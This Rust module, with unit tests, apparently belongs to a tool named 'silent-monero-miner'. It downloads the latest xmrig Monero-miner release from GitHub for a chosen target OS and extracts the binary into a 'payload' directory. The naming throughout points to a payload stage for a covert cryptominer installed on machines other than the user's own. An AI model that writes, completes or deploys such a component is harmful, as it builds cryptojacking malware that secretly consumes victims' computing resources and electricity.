//! Download of prebuilt xmrig binaries from GitHub releases and extraction
//! of the miner binary for the chosen target platform (Windows / macOS / Linux).

use crate::config::{Config, TargetOs};
use anyhow::{anyhow, bail, Context, Result};
use reqwest::blocking::Client;
use std::env;

#[derive(Clone)]
struct Asset {
    url: String,
    name: String,
}

/// Resolve the tag of the latest xmrig release by following the
/// `releases/latest` redirect (avoids the rate-limited GitHub API).
fn latest_release_tag() -> Result<String> {
    let client = Client::new();
    let resp = client
        .get("https://github.com/xmrig/xmrig/releases/latest")
        .send()
        .context("failed to query latest xmrig release")?;
    if !resp.status().is_success() {
        bail!("failed to query latest xmrig release: {}", resp.status());
    }
    let url = resp.url().as_str().to_string();
    let tag = url
        .rsplit('/')
        .next()
        .ok_or_else(|| anyhow!("unexpected release URL: {}", url))?;
    Ok(tag.to_string())
}

fn find_asset(target: TargetOs) -> Result<Asset> {
    let tag = latest_release_tag()?;
    // Asset names follow the pattern: xmrig-<version>-<target>-<arch>.<ext>
    let version = tag.trim_start_matches('v');
    let file_name = match target {
        TargetOs::Windows => format!("xmrig-{}-windows-x64.zip", version),
        TargetOs::MacOs => {
            if env::consts::ARCH == "aarch64" {
                format!("xmrig-{}-macos-arm64.tar.gz", version)
            } else {
                format!("xmrig-{}-macos-x64.tar.gz", version)
            }
        }
        TargetOs::Linux => format!("xmrig-{}-linux-static-x64.tar.gz", version),
    };
    let url = format!("https://github.com/xmrig/xmrig/releases/download/{}/{}", tag, file_name);
    Ok(Asset { url, name: file_name })
}

/// Download the prebuilt xmrig binary for the configured target OS and
/// extract it into `config.payload_dir`.
pub fn download_payload(config: &Config) -> Result<std::path::PathBuf> {
    let target = config.target_os;
    let asset = find_asset(target)?;

    let client = Client::new();
    let resp = client
        .get(&asset.url)
        .send()
        .context("failed to download xmrig asset")?;
    if !resp.status().is_success() {
        bail!("failed to download xmrig asset: {}", resp.status());
    }
    let bytes = resp.bytes().context("failed to read xmrig asset")?.to_vec();

    let bin_name = match target {
        TargetOs::Windows => "xmrig.exe",
        _ => "xmrig",
    };
    let data = extract_binary(&bytes, &asset.name, bin_name)?;

    let dest_dir = std::path::Path::new(&config.payload_dir);
    std::fs::create_dir_all(dest_dir).context("failed to create payload directory")?;
    let dest = dest_dir.join(&bin_name);
    std::fs::write(&dest, &data).context("failed to write payload binary")?;
    Ok(dest)
}

fn extract_binary(data: &[u8], archive_name: &str, bin_name: &str) -> Result<Vec<u8>> {
    if archive_name.ends_with(".zip") {
        extract_from_zip(data, bin_name)
    } else if archive_name.ends_with(".tar.gz") || archive_name.ends_with(".tgz") {
        extract_from_tar_gz(data, bin_name)
    } else {
        bail!("unsupported archive format: {}", archive_name)
    }
}

fn extract_from_zip(data: &[u8], bin_name: &str) -> Result<Vec<u8>> {
    let mut zip =
        zip::ZipArchive::new(std::io::Cursor::new(data)).map_err(|e| anyhow!("failed to open zip: {e}"))?;
    for i in 0..zip.len() {
        let mut file = zip
            .by_index(i)
            .map_err(|e| anyhow!("failed to open zip entry: {e}"))?;
        if file.is_dir() {
            continue;
        }
        let name = file.name().to_string();
        if std::path::Path::new(&name)
            .file_name()
            .map(|s| s == bin_name)
            .unwrap_or(false)
        {
            let mut buf = Vec::new();
            std::io::Read::read_to_end(&mut file, &mut buf)?;
            return Ok(buf);
        }
    }
    bail!("binary '{}' not found in zip archive", bin_name)
}

fn extract_from_tar_gz(data: &[u8], bin_name: &str) -> Result<Vec<u8>> {
    let gz = flate2::read::GzDecoder::new(std::io::Cursor::new(data));
    let mut tar = tar::Archive::new(gz);
    for entry in tar
        .entries()
        .map_err(|e| anyhow!("failed to read tar entries: {e}"))?
    {
        let mut entry = entry.map_err(|e| anyhow!("failed to read tar entry: {e}"))?;
        if !entry.header().entry_type().is_file() {
            continue;
        }
        let path = entry.path().map_err(|e| anyhow!("invalid tar entry path: {e}"))?;
        if path.file_name().map(|s| s == bin_name).unwrap_or(false) {
            let mut buf = Vec::new();
            std::io::Read::read_to_end(&mut entry, &mut buf)?;
            return Ok(buf);
        }
    }
    bail!("binary '{}' not found in tar.gz archive", bin_name)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn make_zip_with_xmrig_exe() -> Vec<u8> {
        let mut zw = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        let options: zip::write::SimpleFileOptions = Default::default();
        zw.add_directory("xmrig-6.27.0/", options).unwrap();
        zw.start_file("xmrig-6.27.0/xmrig.exe", options).unwrap();
        zw.write_all(b"fake-exe").unwrap();
        let cursor = zw.finish().unwrap();
        cursor.into_inner()
    }

    fn make_tar_gz_with_xmrig() -> Vec<u8> {
        let mut gz = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        {
            let mut tb = tar::Builder::new(&mut gz);
            let mut header = tar::Header::new_gnu();
            header.set_size(8);
            header.set_mode(0o755);
            header.set_cksum();
            tb.append_data(&mut header, "xmrig-6.27.0/xmrig", &b"fake-bin"[..]).unwrap();
        }
        gz.finish().unwrap()
    }

    #[test]
    fn test_find_asset_windows() {
        let asset = find_asset(TargetOs::Windows).expect("asset for windows");
        assert!(asset.name.ends_with("windows-x64.zip"));
    }

    #[test]
    fn test_download_payload_windows() {
        let dir = std::env::temp_dir().join("silent-monero-miner-test-payload");
        let mut cfg = crate::config::Config::default();
        cfg.target_os = TargetOs::Windows;
        cfg.payload_dir = dir.to_string_lossy().to_string();
        let path = download_payload(&cfg).expect("download payload");
        assert!(path.exists());
        assert_eq!(path.file_name().unwrap().to_string_lossy(), "xmrig.exe");
    }

    #[test]
    fn test_extract_from_zip() {
        let data = make_zip_with_xmrig_exe();
        let out = extract_from_zip(&data, "xmrig.exe").unwrap();
        assert_eq!(out, b"fake-exe");
    }

    #[test]
    fn test_extract_from_tar_gz() {
        let data = make_tar_gz_with_xmrig();
        let out = extract_from_tar_gz(&data, "xmrig").unwrap();
        assert_eq!(out, b"fake-bin");
    }
}
